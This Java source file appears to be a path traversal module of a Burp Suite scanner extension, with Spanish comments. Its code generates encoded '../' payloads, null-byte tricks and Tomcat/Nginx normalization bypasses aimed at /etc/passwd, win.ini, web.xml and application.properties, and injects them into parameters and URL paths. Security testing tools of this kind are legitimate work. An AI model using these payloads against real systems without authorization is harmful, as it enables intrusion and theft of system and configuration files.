package com.blackcore.appsecsweep.modules;

import burp.api.montoya.http.message.params.HttpParameterType;
import burp.api.montoya.http.message.params.ParsedHttpParameter;
import burp.api.montoya.http.message.requests.HttpRequest;
import com.blackcore.appsecsweep.core.Profile;
import com.blackcore.appsecsweep.core.TestCase;
import com.blackcore.appsecsweep.core.TestCase.Expect;
import com.blackcore.appsecsweep.util.Json;

import java.util.*;
import java.util.regex.Pattern;

/**
 * Path traversal / LFI (solo lectura, no disruptivo):
 * - Parámetros con nombre o valor de archivo/ruta (query, form, JSON) y puntos marcados.
 * - Segmentos de la ruta (recursos estáticos, descargas) y bypass de normalización (..;/, %2e, doble codificación).
 * - Codificaciones: ../, ..\, %2e%2e%2f, %252e, ..%2f, ..%5c, ....//, overlong UTF-8, byte nulo, rutas absolutas, file://.
 * Indicador: contenido conocido de /etc/passwd, win.ini, web.xml o application.properties.
 */
public final class PathTraversal {
    private PathTraversal() {}

    /** Payload: valor, si ya viene codificado para URL (no se vuelve a codificar) y etiqueta. */
    public record P(String value, boolean preEncoded, String label) {}

    static final Pattern FILE_PARAM = Pattern.compile("(?i).*(file|path|filename|fname|doc|document|template|tpl|page|include|inc|lang|"
            + "locale|dir|folder|download|attachment|image|img|avatar|report|resource|load|read|view|style|theme|log|pdf|xml|name)$");

    static final String[] TARGETS_UNIX = {"etc/passwd"};
    static final String[] TARGETS_WIN = {"windows/win.ini"};
    static final String[] TARGETS_APP = {"WEB-INF/web.xml", "application.properties", "application.yml", "config/application.properties"};

    /** Lista completa de payloads. */
    public static List<P> payloads(String original) {
        List<P> out = new ArrayList<>();
        for (int depth : new int[]{3, 6, 10}) {
            String up = "../".repeat(depth);
            for (String t : TARGETS_UNIX) {
                out.add(new P(up + t, false, depth + "×../ " + t));
                out.add(new P("..%2f".repeat(depth) + t.replace("/", "%2f"), true, depth + "×..%2f " + t));
                out.add(new P("%2e%2e%2f".repeat(depth) + t.replace("/", "%2f"), true, depth + "×%2e%2e%2f " + t));
                out.add(new P("%252e%252e%252f".repeat(depth) + t.replace("/", "%252f"), true, depth + "× doble codificación " + t));
                out.add(new P("....//".repeat(depth) + t, false, depth + "×....// (filtro no recursivo) " + t));
                out.add(new P("%c0%ae%c0%ae/".repeat(depth) + t, true, depth + "× UTF-8 overlong " + t));
                out.add(new P("..;/".repeat(depth) + t, true, depth + "×..;/ " + t));
            }
            for (String t : TARGETS_WIN) {
                out.add(new P("..\\".repeat(depth) + t.replace("/", "\\"), false, depth + "×..\\ " + t));
                out.add(new P("..%5c".repeat(depth) + t.replace("/", "%5c"), true, depth + "×..%5c " + t));
            }
        }
        for (String t : TARGETS_APP) {
            out.add(new P("../" + t, false, "../" + t));
            out.add(new P("../../" + t, false, "../../" + t));
            out.add(new P("/" + t, false, "/" + t));
        }
        out.add(new P("/etc/passwd", false, "ruta absoluta /etc/passwd"));
        out.add(new P("file:///etc/passwd", false, "file:///etc/passwd"));
        out.add(new P("C:\\windows\\win.ini", false, "ruta absoluta C:\\windows\\win.ini"));
        out.add(new P("../../../../../../etc/passwd%00", true, "byte nulo"));
        String ext = extension(original);
        if (!ext.isEmpty()) {
            out.add(new P("../../../../../../etc/passwd%00." + ext, true, "byte nulo + ." + ext));
            out.add(new P("../../../../../../etc/passwd#." + ext, true, "fragmento + ." + ext));
        }
        if (original.contains("/")) {
            String dir = original.substring(0, original.lastIndexOf('/') + 1);
            out.add(new P(dir + "../../../../../../etc/passwd", false, "prefijo original + ../"));
        }
        return out;
    }

    static String extension(String v) {
        int q = v.indexOf('?');
        if (q >= 0) v = v.substring(0, q);
        int dot = v.lastIndexOf('.');
        int slash = Math.max(v.lastIndexOf('/'), v.lastIndexOf('\\'));
        return dot > slash && dot < v.length() - 1 && v.length() - dot <= 6 ? v.substring(dot + 1) : "";
    }

    static boolean fileLike(String name, String value) {
        return FILE_PARAM.matcher(name).matches() || !extension(value).isEmpty() || value.contains("/") || value.contains("\\");
    }

    public static void generate(Context c, List<TestCase> out) {
        if (!c.on(Profile.M_TRAVERSAL)) return;

        // Puntos marcados: se prueban siempre, sin importar el nombre
        if (c.markers != null && !c.markers.isEmpty()) {
            for (Markers.Point pt : c.markers.points) {
                if (pt.where() == Markers.Where.HEADER) continue;
                boolean urlCtx = pt.where() == Markers.Where.URL || pt.where() == Markers.Where.BODY_FORM;
                for (P p : payloads(pt.original())) {
                    if (p.preEncoded() && !urlCtx) continue;
                    HttpRequest r = p.preEncoded() ? c.markers.withRaw(pt, p.value()) : c.markers.with(pt, p.value());
                    out.add(tc("MARCADOR", pt.label(), p, r));
                }
            }
            pathSegments(c, out);
            return;
        }

        for (ParsedHttpParameter prm : c.base.parameters()) {
            HttpParameterType type = prm.type();
            if (type != HttpParameterType.URL && type != HttpParameterType.BODY) continue;
            String o = InputMutators.urlDecode(prm.value());
            if (!fileLike(prm.name(), o)) continue;
            for (P p : payloads(o)) {
                HttpRequest r = p.preEncoded() ? rawParam(c, prm, p.value())
                        : c.base.withUpdatedParameters(InputMutators.param(type, prm.name(), p.value()));
                out.add(tc(type == HttpParameterType.URL ? "QUERY" : "FORM", prm.name(), p, r));
            }
        }
        if (c.json != null) {
            List<List<Object>> leaves = new ArrayList<>();
            Json.leafPaths(c.json, new ArrayList<>(), leaves);
            for (List<Object> path : leaves) {
                if (!(Json.get(c.json, path) instanceof String o)) continue;
                if (!fileLike(Json.leafName(path), o)) continue;
                for (P p : payloads(o)) {
                    if (p.preEncoded()) continue; // en JSON no se decodifica URL
                    out.add(tc("JSON", Json.pathToString(path), p, c.base.withBody(Json.write(Json.with(c.json, path, p.value())))));
                }
            }
        }
        pathSegments(c, out);
    }

    /** Traversal en la ruta: reemplaza el último segmento y prueba bypass de normalización del proxy/servidor. */
    private static void pathSegments(Context c, List<TestCase> out) {
        String full = c.base.path();
        int q = full.indexOf('?');
        String path = q >= 0 ? full.substring(0, q) : full;
        String query = q >= 0 ? full.substring(q) : "";
        int last = path.lastIndexOf('/');
        if (last < 0) return;
        String dir = path.substring(0, last + 1);
        String lastSeg = path.substring(last + 1);
        List<String[]> v = new ArrayList<>();
        if (!extension(lastSeg).isEmpty() || path.matches("(?i).*/(static|assets|public|files?|download|docs?|images?|img|media|resources?|uploads?)/.*")) {
            v.add(new String[]{dir + "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", "ruta: ..%2f × 6"});
            v.add(new String[]{dir + "%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd", "ruta: %2e%2e/ × 6"});
            v.add(new String[]{dir + "..%252f..%252f..%252f..%252f..%252f..%252fetc%252fpasswd", "ruta: doble codificación"});
            v.add(new String[]{dir + "....//....//....//....//....//....//etc/passwd", "ruta: ....//"});
            v.add(new String[]{dir + "..%5c..%5c..%5c..%5c..%5c..%5cwindows%5cwin.ini", "ruta: ..%5c win.ini"});
        }
        // Bypass de normalización entre proxy/gateway y servidor de aplicaciones
        v.add(new String[]{dir + "..;/WEB-INF/web.xml", "ruta: ..;/WEB-INF/web.xml (Tomcat)"});
        v.add(new String[]{dir + "..;/..;/WEB-INF/web.xml", "ruta: ..;/..;/WEB-INF/web.xml"});
        v.add(new String[]{dir + "%2e%2e;/WEB-INF/web.xml", "ruta: %2e%2e;/"});
        v.add(new String[]{dir + ".%2e/WEB-INF/web.xml", "ruta: .%2e/"});
        v.add(new String[]{dir + "static..%2f..%2fWEB-INF/web.xml", "ruta: alias off-by-slash (Nginx)"});
        Set<String> seen = new HashSet<>();
        for (String[] x : v) {
            if (!seen.add(x[0])) continue;
            out.add(new TestCase(Profile.M_TRAVERSAL, "PATH", "ruta " + dir, x[1], c.base.withPath(x[0] + query), Expect.PROBE,
                    "Path traversal en la ruta").indicators(Payloads.FILE_INDICATORS));
        }
    }

    private static TestCase tc(String loc, String param, P p, HttpRequest r) {
        return new TestCase(Profile.M_TRAVERSAL, loc, param, p.label(), r, Expect.PROBE, "Path traversal")
                .indicators(Payloads.FILE_INDICATORS);
    }

    /** Reemplaza el valor de un parámetro sin volver a codificarlo (payloads ya codificados). */
    private static HttpRequest rawParam(Context c, ParsedHttpParameter prm, String raw) {
        String rx = "((?:^|[?&])" + Pattern.quote(prm.name()) + "=)[^&]*";
        String repl = "$1" + java.util.regex.Matcher.quoteReplacement(raw);
        if (prm.type() == HttpParameterType.URL) return c.base.withPath(c.base.path().replaceFirst(rx, repl));
        return c.base.withBody(c.body.replaceFirst(rx, repl));
    }
}
